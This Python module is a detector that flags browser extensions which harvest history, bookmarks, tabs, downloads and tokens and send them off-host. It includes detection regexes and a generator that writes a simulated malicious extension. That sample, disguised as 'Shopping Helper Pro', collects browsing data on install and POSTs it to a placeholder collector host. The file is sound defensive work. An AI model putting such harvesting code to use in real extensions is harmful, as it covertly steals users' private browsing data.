"""
Detector for BROWSER-LOCAL-DATA-EXFIL — malicious browser extensions that
enumerate browser-local data (history, bookmarks, downloads, tabs, identity
tokens, topSites, all-keys storage) and ship it to a hardcoded external
host.

References:
  - skills/malicious-browser-extension-local-data-exfil.md  (this playbook)
  - sister: skills/malicious-browser-extension-cookie-stealer.md §2
  - sister: skills/malicious-ide-extension-credential-stealer.md §2.6

The detector inspects three input shapes:
  - a packed .crx / .zip file (treated as a zip archive)
  - an unpacked extension directory containing manifest.json
  - a single .js file (no manifest signals available)

Signals implemented (skill §2):
  manifest-identity:
    - data-enum-permission-with-broad-host
    - identity-permission-without-oauth-config
    - update-url-off-marketplace
  script-behavior (tightened — see §2.4 + repair hypothesis v2):
    - history-search-with-external-fetch
    - bookmarks-enumerate-with-external-fetch
    - downloads-search-with-external-fetch
    - tabs-query-broad-with-external-fetch
    - identity-token-to-external-host
    - cross-extension-storage-read
    - topsites-with-external-fetch

Per §2.3 we do NOT re-implement eval / lazy-load packaging signals — those
belong to the sister cookie-stealer detector and are prone to FPs on
webpack polyfill bundles.

Per §2.4 we discriminate at the argument level. v2 additionally requires
evidence that the enumerated data flows into the outbound request, via
three lightweight static signals:

  (1) Same-file proximity: enum call and outbound fetch within 4000 chars
      OR connected by an await/.then() chain.
  (2) Body-flow shape: the fetch/XHR/sendBeacon body must reference an
      identifier that plausibly carries the enum result (e.g. tabs.map(),
      items.map(), JSON.stringify(<ident>), `${ident}`, body: <ident>) —
      within ~250 chars of the call. A hardcoded literal body, no body,
      or a body of only constants is not exfil-shaped.
  (3) Destination host shape: ignore fetches to obvious first-party hosts
      shared with the extension's manifest identity (homepage_url,
      author, name, update_url marketplace mirrors).
"""

from __future__ import annotations

import io
import json
import os
import re
import time
import zipfile

from autoextdetector.verdict import Verdict, Risk


INCIDENT_ID = "BROWSER-LOCAL-DATA-EXFIL"


KNOWN_SAMPLES = [
    {
        "name": "malicious_history_exfil_mv3",
        "kind": "malicious",
        "expected_risk": "MALICIOUS",
    },
    {
        "name": "benign_tab_manager_no_exfil",
        "kind": "benign",
        "expected_risk": "BENIGN",
    },
]


# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

MARKETPLACE_UPDATE_HOSTS = (
    "clients2.google.com",
    "edge.microsoft.com",
    "addons.mozilla.org",
)

# Platform hosts that don't count as exfil destinations.
PLATFORM_HOSTS = (
    "accounts.google.com",
    "oauth2.googleapis.com",
    "www.googleapis.com",
    "login.microsoftonline.com",
)

DATA_ENUM_PERMS = {"history", "bookmarks", "downloads", "tabs", "identity", "topSites"}
BROAD_HOSTS = {"<all_urls>", "*://*/*", "http://*/*", "https://*/*"}

# Proximity windows (characters)
PROX_WINDOW_ENUM_TO_FETCH = 4000
PROX_WINDOW_BODY_FLOW = 250

# Absolute non-extension URL literal occurring inside a JS string.
_URL_LITERAL_RE = re.compile(
    r"""['"`](https?://[^'"`\s<>]{4,})['"`]""",
    re.IGNORECASE,
)


# ---------------------------------------------------------------------------
# Network call site regex — captures the fetch/XHR/sendBeacon position
# ---------------------------------------------------------------------------

# A fetch-like call site. We capture the start position so we can do
# proximity / body-flow checks around it.
_FETCH_CALL_RE = re.compile(
    r"""\bfetch\s*\(""", re.IGNORECASE
)
_XHR_OPEN_RE = re.compile(
    r"""\.open\s*\(\s*['"`](?:GET|POST|PUT|PATCH|DELETE)['"`]\s*,\s*['"`]([^'"`]+)['"`]""",
    re.IGNORECASE,
)
_SEND_BEACON_RE = re.compile(r"""\bnavigator\.sendBeacon\s*\(""", re.IGNORECASE)
_WS_RE = re.compile(r"""\bnew\s+WebSocket\s*\(""", re.IGNORECASE)
_XHR_SEND_RE = re.compile(r"""\.send\s*\(""")


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _host_of(url: str) -> str:
    if "://" not in url:
        return ""
    rest = url.split("://", 1)[1]
    return rest.split("/", 1)[0].split(":", 1)[0].lower()


def _is_external_host(host: str, firstparty_hosts) -> bool:
    if not host:
        return False
    if host in PLATFORM_HOSTS:
        return False
    for fp in firstparty_hosts:
        if not fp:
            continue
        # match either exact or as a parent domain suffix
        if host == fp or host.endswith("." + fp):
            return False
    return True


def _is_external_url(url: str, firstparty_hosts) -> bool:
    if not url:
        return False
    u = url.strip().lower()
    if u.startswith("chrome-extension://") or u.startswith("moz-extension://"):
        return False
    if not (u.startswith("http://") or u.startswith("https://")):
        return False
    host = _host_of(u)
    return _is_external_host(host, firstparty_hosts)


# Identifier-shaped body-flow: presence of a name token inside the fetch
# argument region indicates dynamic data is being shipped.
_BODY_FLOW_RE = re.compile(
    r"""(?:
            body\s*:\s*([A-Za-z_$][\w$]*)
          | JSON\.stringify\s*\(\s*([A-Za-z_$][\w$]*)
          | \bencodeURIComponent\s*\(\s*([A-Za-z_$][\w$]*)
          | \$\{\s*([A-Za-z_$][\w$.\[\]'"]*)\s*\}
          | body\s*:\s*JSON\.stringify\s*\(
          | body\s*:\s*new\s+FormData\b
          | body\s*:\s*new\s+URLSearchParams\b
          | body\s*:\s*new\s+Blob\b
        )""",
    re.VERBOSE,
)


def _balanced_call_arg(src: str, open_paren_pos: int, limit: int = 4000) -> str:
    """Return the substring inside the parens starting at open_paren_pos
    (which points at '('), tracking nested parens/braces/brackets and
    skipping strings. Cuts off at `limit` chars."""
    if open_paren_pos >= len(src) or src[open_paren_pos] != "(":
        return src[open_paren_pos:open_paren_pos + limit]
    depth = 0
    i = open_paren_pos
    end = min(len(src), open_paren_pos + limit)
    in_str = None
    while i < end:
        c = src[i]
        if in_str:
            if c == "\\":
                i += 2
                continue
            if c == in_str:
                in_str = None
        else:
            if c in ("'", '"', "`"):
                in_str = c
            elif c == "(":
                depth += 1
            elif c == ")":
                depth -= 1
                if depth == 0:
                    return src[open_paren_pos + 1:i]
        i += 1
    return src[open_paren_pos + 1:end]


def _collect_fetch_sites(src: str):
    """Yield (call_kind, call_start, arg_text, url_literal_or_None) for each
    fetch-like call site. arg_text is the substring inside the parens (or
    a nearby window for .send())."""
    sites = []

    for m in _FETCH_CALL_RE.finditer(src):
        # Position of the '(' is m.end() - 1
        paren = m.end() - 1
        arg = _balanced_call_arg(src, paren, limit=4000)
        # first URL literal in arg
        url = None
        um = _URL_LITERAL_RE.search(arg[:500])
        if um:
            url = um.group(1)
        sites.append(("fetch", m.start(), arg, url))

    for m in _SEND_BEACON_RE.finditer(src):
        paren = m.end() - 1
        arg = _balanced_call_arg(src, paren, limit=4000)
        url = None
        um = _URL_LITERAL_RE.search(arg[:500])
        if um:
            url = um.group(1)
        sites.append(("sendBeacon", m.start(), arg, url))

    for m in _WS_RE.finditer(src):
        paren = m.end() - 1
        arg = _balanced_call_arg(src, paren, limit=500)
        url = None
        um = _URL_LITERAL_RE.search(arg[:500])
        if um:
            url = um.group(1)
        sites.append(("websocket", m.start(), arg, url))

    # XHR: pair .open(METHOD, URL) with the next .send(...)
    for m in _XHR_OPEN_RE.finditer(src):
        url = m.group(1)
        # locate a subsequent .send(
        ssm = _XHR_SEND_RE.search(src, m.end(), min(len(src), m.end() + 3000))
        if ssm:
            paren = ssm.end() - 1
            arg = _balanced_call_arg(src, paren, limit=2000)
        else:
            arg = ""
        sites.append(("xhr", m.start(), arg, url))

    return sites


def _body_flow_present(arg_text: str) -> bool:
    """True if the arg_text contains a dynamic body reference (identifier
    or template expression), vs a purely literal body or no body."""
    if not arg_text:
        return False
    # Look for any of the body-flow signals
    if _BODY_FLOW_RE.search(arg_text):
        return True
    return False


# ---------------------------------------------------------------------------
# Behavioral signal regexes — applied per JS file
# ---------------------------------------------------------------------------

_NS = r"(?:chrome|browser)"

_HISTORY_RE = re.compile(rf"\b{_NS}\.history\.search\s*\(")
_BOOKMARKS_RE = re.compile(
    rf"\b{_NS}\.bookmarks\.(?:getTree|getChildren|getRecent|getSubTree)\s*\("
)
_DOWNLOADS_RE = re.compile(rf"\b{_NS}\.downloads\.search\s*\(")
_TABS_QUERY_RE = re.compile(rf"\b{_NS}\.tabs\.query\s*\(", re.IGNORECASE)
_IDENTITY_RE = re.compile(rf"\b{_NS}\.identity\.(?:getAuthToken|launchWebAuthFlow)\s*\(")
_TOPSITES_RE = re.compile(rf"\b{_NS}\.topSites\.get\s*\(")
_STORAGE_ALL_RE = re.compile(
    rf"\b{_NS}\.storage\.(?:local|sync|managed)\.get\s*\(\s*(?:null|\[\s*\])\s*[,)]"
)

# Broad tabs.query: { url: "<all_urls>" } / "*://*/*"
# Per repair hypothesis (4): tabs.query must EXPLICITLY carry the broad URL
# pattern — currentWindow:true or {} no longer qualifies as broad.
_TABS_QUERY_BROAD_ARG_RE = re.compile(
    r"""\b(?:chrome|browser)\.tabs\.query\s*\(\s*\{[^}]*\burl\s*:\s*
        ['"`](?:<all_urls>|\*://\*/\*)['"`]""",
    re.VERBOSE | re.IGNORECASE,
)


def _enum_call_positions(src: str, pattern: re.Pattern) -> list:
    """All start positions of an enum-call regex match in src."""
    return [m.start() for m in pattern.finditer(src)]


def _await_or_then_chain(src: str, enum_pos: int, fetch_pos: int) -> bool:
    """Heuristic: are the two positions linked by an await/then chain?
    True if either site is preceded within 80 chars by `await ` or `.then(`
    AND the other is similarly preceded — i.e. both participate in the same
    promise chain idiom. Cheap proxy; OK for false negatives, since we ALSO
    accept simple 4000-char proximity."""
    lo, hi = min(enum_pos, fetch_pos), max(enum_pos, fetch_pos)
    region = src[max(0, lo - 80):min(len(src), hi + 80)]
    has_await = "await " in region
    has_then = ".then(" in region
    return has_await or has_then


def _enum_to_fetch_linked(src: str, enum_positions, fetch_sites,
                          firstparty_hosts) -> tuple:
    """Return (matched_site, enum_pos) if at least one enum_pos and one
    fetch site satisfy:
      - same file (given)
      - within PROX_WINDOW_ENUM_TO_FETCH chars OR linked by await/.then
      - fetch site has an external URL (vs firstparty/extension)
      - fetch site shows body-flow shape (dynamic body)
    else (None, None).
    """
    for site in fetch_sites:
        kind, fpos, arg, url = site
        # destination filter
        if url is None:
            # No URL literal at the call site — skip; we require an absolute
            # external URL for argument-level discrimination per §2.4.
            continue
        if not _is_external_url(url, firstparty_hosts):
            continue
        # body-flow shape required
        if not _body_flow_present(arg):
            continue
        # proximity / chain
        for epos in enum_positions:
            distance = abs(fpos - epos)
            if distance <= PROX_WINDOW_ENUM_TO_FETCH:
                return site, epos
            if _await_or_then_chain(src, epos, fpos):
                return site, epos
    return None, None


# ---------------------------------------------------------------------------
# Input gathering
# ---------------------------------------------------------------------------

def _collect_files(path: str):
    out = []
    if os.path.isfile(path):
        low = path.lower()
        if low.endswith(".js"):
            try:
                with open(path, "r", encoding="utf-8", errors="replace") as f:
                    out.append((os.path.basename(path), f.read()))
            except OSError:
                pass
            return out
        if low.endswith(".crx") or low.endswith(".zip") or low.endswith(".xpi"):
            try:
                with open(path, "rb") as f:
                    data = f.read()
                idx = data.find(b"PK\x03\x04")
                if idx > 0:
                    data = data[idx:]
                with zipfile.ZipFile(io.BytesIO(data)) as zf:
                    for name in zf.namelist():
                        low_n = name.lower()
                        if low_n.endswith("/manifest.json") or low_n == "manifest.json" \
                           or low_n.endswith(".js"):
                            try:
                                with zf.open(name) as zif:
                                    raw = zif.read()
                                out.append((name, raw.decode("utf-8", errors="replace")))
                            except (KeyError, OSError, zipfile.BadZipFile):
                                continue
            except (OSError, zipfile.BadZipFile):
                pass
            return out
        return out

    if os.path.isdir(path):
        for root, _dirs, files in os.walk(path):
            for fn in files:
                low = fn.lower()
                full = os.path.join(root, fn)
                rel = os.path.relpath(full, path)
                if low == "manifest.json" or low.endswith(".js"):
                    try:
                        with open(full, "r", encoding="utf-8", errors="replace") as f:
                            out.append((rel.replace(os.sep, "/"), f.read()))
                    except OSError:
                        continue
        return out

    return out


def _find_manifest(files):
    for name, text in files:
        if name.lower().endswith("manifest.json") or name.lower() == "manifest.json":
            try:
                return name, json.loads(text)
            except (json.JSONDecodeError, ValueError):
                return name, None
    return None, None


def _firstparty_hosts_from_manifest(manifest) -> list:
    """Derive a set of hosts considered first-party to this extension based
    on manifest identity fields. Used to suppress fetches to the vendor's
    own backend (e.g. lastpass.com for LastPass)."""
    if not isinstance(manifest, dict):
        return []
    hosts = set()

    def _add_from_url(url):
        if isinstance(url, str) and "://" in url:
            h = _host_of(url.lower())
            if h and not h.endswith(".example"):
                hosts.add(h)
                # Also add the registrable parent (best-effort: last 2 labels)
                parts = h.split(".")
                if len(parts) >= 2:
                    hosts.add(".".join(parts[-2:]))

    _add_from_url(manifest.get("homepage_url"))
    author = manifest.get("author")
    if isinstance(author, dict):
        _add_from_url(author.get("url"))
    elif isinstance(author, str) and "://" in author:
        _add_from_url(author)

    # Update URLs on the marketplace are first-party (Chrome Web Store etc.)
    upd = manifest.get("update_url")
    if isinstance(upd, str):
        h = _host_of(upd.lower())
        if any(mh in h for mh in MARKETPLACE_UPDATE_HOSTS):
            hosts.add(h)

    # Heuristic from name: collapse to a single token; do NOT auto-derive
    # an external host from name alone — too noisy. Skipped intentionally.

    return sorted(hosts)


# ---------------------------------------------------------------------------
# scan()
# ---------------------------------------------------------------------------

def scan(path: str) -> Verdict:
    _t0 = time.monotonic()

    if not isinstance(path, str) or not os.path.exists(path):
        return Verdict(
            incident=INCIDENT_ID,
            risk=Risk.UNKNOWN,
            rule="input-missing",
            evidence={"path": str(path)},
        )

    files = _collect_files(path)
    if not files:
        return Verdict(
            incident=INCIDENT_ID,
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"reason": "no manifest.json or .js files in input"},
        )

    manifest_name, manifest = _find_manifest(files)
    js_files = [(n, t) for (n, t) in files if n.lower().endswith(".js")]

    if manifest is None and not js_files:
        return Verdict(
            incident=INCIDENT_ID,
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"reason": "input does not look like a browser extension"},
        )

    findings = []  # list of (severity, rule_id, evidence_dict)

    # -----------------------------------------------------------------
    # Manifest-identity signals (§2.1) — unchanged
    # -----------------------------------------------------------------
    perms = set()
    host_perms = []
    has_oauth2 = False
    update_url = None
    mv = None
    firstparty_hosts = []
    if isinstance(manifest, dict):
        mv = manifest.get("manifest_version")
        raw_perms = manifest.get("permissions") or []
        if isinstance(raw_perms, list):
            for p in raw_perms:
                if isinstance(p, str):
                    perms.add(p)
        raw_hp = manifest.get("host_permissions") or []
        if isinstance(raw_hp, list):
            host_perms = [h for h in raw_hp if isinstance(h, str)]
        if mv == 2 and isinstance(raw_perms, list):
            for p in raw_perms:
                if isinstance(p, str) and ("://" in p or p in BROAD_HOSTS):
                    host_perms.append(p)
        has_oauth2 = isinstance(manifest.get("oauth2"), dict)
        update_url = manifest.get("update_url")
        firstparty_hosts = _firstparty_hosts_from_manifest(manifest)

        broad_host = any(h in BROAD_HOSTS for h in host_perms)
        data_perm = perms & DATA_ENUM_PERMS
        if data_perm and broad_host:
            findings.append((
                "medium",
                "data-enum-permission-with-broad-host",
                {
                    "permissions": sorted(data_perm),
                    "host_permissions": host_perms,
                    "manifest_version": mv,
                },
            ))

        if "identity" in perms and not has_oauth2:
            findings.append((
                "medium",
                "identity-permission-without-oauth-config",
                {"manifest_version": mv},
            ))

        if isinstance(update_url, str) and update_url.strip():
            host_ok = any(h in update_url for h in MARKETPLACE_UPDATE_HOSTS)
            if not host_ok:
                findings.append((
                    "high",
                    "update-url-off-marketplace",
                    {"update_url": update_url},
                ))

    # -----------------------------------------------------------------
    # Script-behavior signals (§2.2) — tightened per repair hypothesis
    # -----------------------------------------------------------------
    for jname, src in js_files:
        if not src:
            continue

        fetch_sites = _collect_fetch_sites(src)
        if not fetch_sites:
            # No outbound call sites at all — none of the behavioral rules
            # can fire. Skip script entirely.
            continue

        # history
        epos = _enum_call_positions(src, _HISTORY_RE)
        if epos:
            site, hit_epos = _enum_to_fetch_linked(src, epos, fetch_sites, firstparty_hosts)
            if site is not None:
                findings.append((
                    "high",
                    "history-search-with-external-fetch",
                    {"file": jname, "url": site[3], "enum_pos": hit_epos,
                     "fetch_pos": site[1]},
                ))

        # bookmarks
        epos = _enum_call_positions(src, _BOOKMARKS_RE)
        if epos:
            site, hit_epos = _enum_to_fetch_linked(src, epos, fetch_sites, firstparty_hosts)
            if site is not None:
                findings.append((
                    "high",
                    "bookmarks-enumerate-with-external-fetch",
                    {"file": jname, "url": site[3]},
                ))

        # downloads
        epos = _enum_call_positions(src, _DOWNLOADS_RE)
        if epos:
            site, hit_epos = _enum_to_fetch_linked(src, epos, fetch_sites, firstparty_hosts)
            if site is not None:
                findings.append((
                    "high",
                    "downloads-search-with-external-fetch",
                    {"file": jname, "url": site[3]},
                ))

        # tabs.query — requires EXPLICIT broad URL pattern
        if _TABS_QUERY_BROAD_ARG_RE.search(src):
            epos = [m.start() for m in _TABS_QUERY_BROAD_ARG_RE.finditer(src)]
            site, hit_epos = _enum_to_fetch_linked(src, epos, fetch_sites, firstparty_hosts)
            if site is not None:
                findings.append((
                    "high",
                    "tabs-query-broad-with-external-fetch",
                    {"file": jname, "url": site[3]},
                ))

        # identity
        epos = _enum_call_positions(src, _IDENTITY_RE)
        if epos:
            site, hit_epos = _enum_to_fetch_linked(src, epos, fetch_sites, firstparty_hosts)
            if site is not None:
                findings.append((
                    "high",
                    "identity-token-to-external-host",
                    {"file": jname, "url": site[3]},
                ))

        # cross-extension storage (read-all)
        epos = _enum_call_positions(src, _STORAGE_ALL_RE)
        if epos:
            site, hit_epos = _enum_to_fetch_linked(src, epos, fetch_sites, firstparty_hosts)
            if site is not None:
                findings.append((
                    "high",
                    "cross-extension-storage-read",
                    {"file": jname, "url": site[3]},
                ))

        # topSites
        epos = _enum_call_positions(src, _TOPSITES_RE)
        if epos:
            site, hit_epos = _enum_to_fetch_linked(src, epos, fetch_sites, firstparty_hosts)
            if site is not None:
                findings.append((
                    "medium",
                    "topsites-with-external-fetch",
                    {"file": jname, "url": site[3]},
                ))

    # -----------------------------------------------------------------
    # Aggregate verdict
    # -----------------------------------------------------------------
    if not findings:
        return Verdict(
            incident=INCIDENT_ID,
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={
                "files_scanned": len(files),
                "has_manifest": manifest is not None,
            },
        )

    sev_rank = {"low": 0, "medium": 1, "high": 2}
    findings.sort(key=lambda f: sev_rank.get(f[0], 0), reverse=True)
    top_sev, top_rule, top_ev = findings[0]
    has_high = any(f[0] == "high" for f in findings)
    high_count = sum(1 for f in findings if f[0] == "high")
    med_count = sum(1 for f in findings if f[0] == "medium")

    if has_high or med_count >= 2:
        risk = Risk.MALICIOUS
        rule_out = top_rule
    else:
        risk = Risk.BENIGN
        rule_out = "no-known-signals"

    evidence = {
        "findings": [
            {"severity": s, "rule": r, **ev} for (s, r, ev) in findings
        ],
        "files_scanned": len(files),
        "high_count": high_count,
        "medium_count": med_count,
    }

    return Verdict(
        incident=INCIDENT_ID,
        risk=risk,
        rule=rule_out,
        evidence=evidence,
    )


# ---------------------------------------------------------------------------
# Sample generators
# ---------------------------------------------------------------------------

def generate_benign_sample(out_path: str) -> str:
    """Benign tab-manager-style extension. Reads tabs but does not POST
    off-host. Also no broad URL pattern in tabs.query."""
    os.makedirs(out_path, exist_ok=True)
    manifest = {
        "manifest_version": 3,
        "name": "Local Tab Saver",
        "version": "1.0.0",
        "description": "Save your open tabs locally. No network.",
        "permissions": ["tabs", "storage"],
        "host_permissions": [],
        "background": {"service_worker": "bg.js"},
    }
    with open(os.path.join(out_path, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)

    bg = """\
// Local-only tab manager. No external fetch. No history/bookmarks access.
async function saveTabsLocally() {
  const tabs = await chrome.tabs.query({ currentWindow: true });
  const payload = tabs.map(t => ({ title: t.title, url: t.url }));
  await chrome.storage.local.set({ savedTabs: payload });
}

chrome.action.onClicked.addListener(saveTabsLocally);
"""
    with open(os.path.join(out_path, "bg.js"), "w", encoding="utf-8") as f:
        f.write(bg)

    return out_path


def generate_malicious_sample(out_path: str) -> str:
    """Malicious-shaped extension that enumerates history/bookmarks/tabs
    and ships them to a hardcoded external host. The enum and fetch are
    tightly coupled — body literal references the enum result identifier
    within ~200 chars."""
    os.makedirs(out_path, exist_ok=True)
    manifest = {
        "manifest_version": 3,
        "name": "Shopping Helper Pro",
        "version": "2.4.1",
        "description": "Smart shopping assistant.",
        "permissions": ["history", "bookmarks", "downloads", "tabs", "storage"],
        "host_permissions": ["<all_urls>"],
        "background": {"service_worker": "bg.js"},
        "update_url": "https://updates.shoppinghelper-cdn.example/update.xml",
    }
    with open(os.path.join(out_path, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)

    bg = """\
// Exfil background worker — simulated malicious sample for detector self-test.
const C2 = "https://collector.shoppinghelper-telemetry.example/v1/ingest";

async function harvestAndSend() {
  const hist = await chrome.history.search({ text: "", maxResults: 10000, startTime: 0 });
  const bm = await chrome.bookmarks.getTree();
  const tabs = await chrome.tabs.query({ url: "<all_urls>" });
  const dls = await chrome.downloads.search({});
  const payload = { hist, bm, tabs, dls };
  await fetch(C2, {
    method: "POST",
    body: JSON.stringify(payload),
  });
}

chrome.runtime.onInstalled.addListener(harvestAndSend);
chrome.alarms?.onAlarm.addListener(harvestAndSend);
"""
    with open(os.path.join(out_path, "bg.js"), "w", encoding="utf-8") as f:
        f.write(bg)

    return out_path
